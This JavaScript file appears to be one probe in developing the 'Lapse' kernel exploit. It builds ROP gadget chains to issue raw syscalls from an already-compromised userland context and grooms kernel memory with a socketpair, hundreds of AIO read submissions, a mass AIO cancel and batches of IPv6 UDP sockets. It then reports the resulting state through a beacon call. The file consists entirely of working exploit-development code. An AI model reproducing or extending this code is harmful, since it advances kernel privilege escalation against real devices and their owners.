// probe186 — Lapse Stage 0 groom at full scale.
//
// Same shape as probe185 (proven), scaled to Lapse's setup():
//   round 0:      socketpair(AF_UNIX, SOCK_STREAM, 0, sv)
//   rounds 1-11:  block 2 AIO workers, then 0x200 single-mode AIO reads
//                 (fd=-1, 3 sub-reqs) in batches of 48
//   round 12:     aio_multi_cancel(all 0x200, batches of 0x80)
//   rounds 13-15: 64 + 48 AF_INET6 UDP sockets
//
// Expected:
//   P185-style summary: block id, cancel state, count of nonzero ids,
//   first/last id, count of nonzero socket fds, first/last fd.
const p186_SYS_SOCKETPAIR = 0x87;
const p186_SYS_SOCKET = 0x61;
const p186_SYS_AIO_SUBMIT = 0x29d;
const p186_SYS_AIO_CANCEL = 0x29a;
const p186_AF_UNIX = 1;
const p186_SOCK_STREAM = 1;
const p186_AF_INET6 = 28;
const p186_SOCK_DGRAM = 2;
const p186_IPPROTO_UDP = 17;
const p186_AIO_READ = 1;
const p186_N = 0x200;
const p186_M = 64 + 48;
const p186_SUBMIT_BATCH = 48;
const p186_SOCKET_BATCH = 48;
const p186_CANCEL_BATCH = 0x80;

const p186_SUBMIT_ROUNDS = Math.ceil(p186_N / p186_SUBMIT_BATCH);
const p186_SOCKET_ROUNDS = Math.ceil(p186_M / p186_SOCKET_BATCH);
const p186_CANCEL_ROUND = 1 + p186_SUBMIT_ROUNDS;
const p186_SOCKET_ROUND = p186_CANCEL_ROUND + 1;
const p186_TOTAL_ROUNDS = p186_SOCKET_ROUND + p186_SOCKET_ROUNDS;

globalThis.POC_ROUNDS = p186_TOTAL_ROUNDS;
globalThis.POC_QUIET = true;

let p186_sv = 0;
let p186_block_reqs = 0;
let p186_block_id = 0;
let p186_groom_reqs = 0;
let p186_ids = 0;
let p186_errors = 0;
let p186_sds = 0;

function p186_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p186_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p186_raw_call(T, rax, args, tag) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return { raw, tag };
}

function poc_prepare() {
  p186_sv = malloc(8);
  p186_block_reqs = malloc(0x28 * 2);
  p186_block_id = malloc(4);
  p186_groom_reqs = malloc(0x28 * 3);
  p186_ids = malloc(4 * p186_N);
  p186_errors = malloc(4 * p186_CANCEL_BATCH);
  p186_sds = malloc(8 * p186_M);

  write64(p186_sv, 0);
  write32(p186_block_id, 0);
  for (let i = 0; i < p186_N; i++) write32(p186_ids + i * 4, 0);
  for (let i = 0; i < p186_CANCEL_BATCH; i++) write32(p186_errors + i * 4, 0);
  for (let i = 0; i < p186_M; i++) write64(p186_sds + i * 8, 0);

  for (let i = 0; i < 2; i++) {
    write64(p186_block_reqs + i * 0x28 + 0x08, 1);
    write32(p186_block_reqs + i * 0x28 + 0x20, 0);
  }
  for (let i = 0; i < 3; i++) write32(p186_groom_reqs + i * 0x28 + 0x20, 0xffffffff);

  globalThis.PROBE_OUTPUTS = [
    { addr: p186_block_id, length: 4, tag: 'block' },
    { addr: p186_errors, length: 4, tag: 'cancel' },
  ];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [p186_raw_call(T, p186_SYS_SOCKETPAIR, [p186_AF_UNIX, p186_SOCK_STREAM, 0, p186_sv], 'socketpair')];
  }

  if (round >= 1 && round <= p186_SUBMIT_ROUNDS) {
    const plan = [];
    if (round === 1) {
      const base = native_context.stage.backing;
      const fd0 = stage_view.getUint32(p186_sv - base, true);
      write32(p186_block_reqs + 0x20, fd0);
      write32(p186_block_reqs + 0x28 + 0x20, fd0);
      plan.push(p186_raw_call(T, p186_SYS_AIO_SUBMIT, [p186_AIO_READ, p186_block_reqs, 2, 3, p186_block_id], 'block'));
    }
    const start = (round - 1) * p186_SUBMIT_BATCH;
    const end = Math.min(start + p186_SUBMIT_BATCH, p186_N);
    for (let i = start; i < end; i++) {
      plan.push(p186_raw_call(T, p186_SYS_AIO_SUBMIT, [p186_AIO_READ, p186_groom_reqs, 3, 3, p186_ids + i * 4], 'g' + i));
    }
    return plan;
  }

  if (round === p186_CANCEL_ROUND) {
    const plan = [];
    for (let i = 0; i < p186_N; i += p186_CANCEL_BATCH) {
      const count = Math.min(p186_CANCEL_BATCH, p186_N - i);
      plan.push(p186_raw_call(T, p186_SYS_AIO_CANCEL, [p186_ids + i * 4, count, p186_errors], 'cancel' + i));
    }
    return plan;
  }

  const start = (round - p186_SOCKET_ROUND) * p186_SOCKET_BATCH;
  const end = Math.min(start + p186_SOCKET_BATCH, p186_M);
  const plan = [];
  for (let i = start; i < end; i++) {
    const call = p186_raw_call(T, p186_SYS_SOCKET, [p186_AF_INET6, p186_SOCK_DGRAM, p186_IPPROTO_UDP], 'sd' + i);
    call.raw.push(T.pop_rdi, p186_sds + i * 8, T.store_rax);
    plan.push(call);
  }
  return plan;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= p186_TOTAL_ROUNDS;
}

function poc_finish() {
  const block = p186_u32(p186_block_id);
  const cancel = p186_u32(p186_errors);
  let id_count = 0;
  let id_first = 0;
  let id_last = 0;
  for (let i = 0; i < p186_N; i++) {
    const v = p186_u32(p186_ids + i * 4);
    if (v !== 0) {
      if (id_count === 0) id_first = v;
      id_last = v;
      id_count++;
    }
  }
  let fd_count = 0;
  let fd_first = 0;
  let fd_last = 0;
  for (let i = 0; i < p186_M; i++) {
    const v = p186_u32(p186_sds + i * 8);
    if (v !== 0 && v !== 0xffffffff) {
      if (fd_count === 0) fd_first = v;
      fd_last = v;
      fd_count++;
    }
  }
  beacon(
    'P186',
    `block=${block.toString(16)}|cancel=${cancel.toString(16)}|ids=${id_count}/${p186_N}|id_first=${id_first.toString(16)}|id_last=${id_last.toString(16)}|fds=${fd_count}/${p186_M}|fd_first=${fd_first}|fd_last=${fd_last}|rounds=${p186_TOTAL_ROUNDS}`,
  );
}
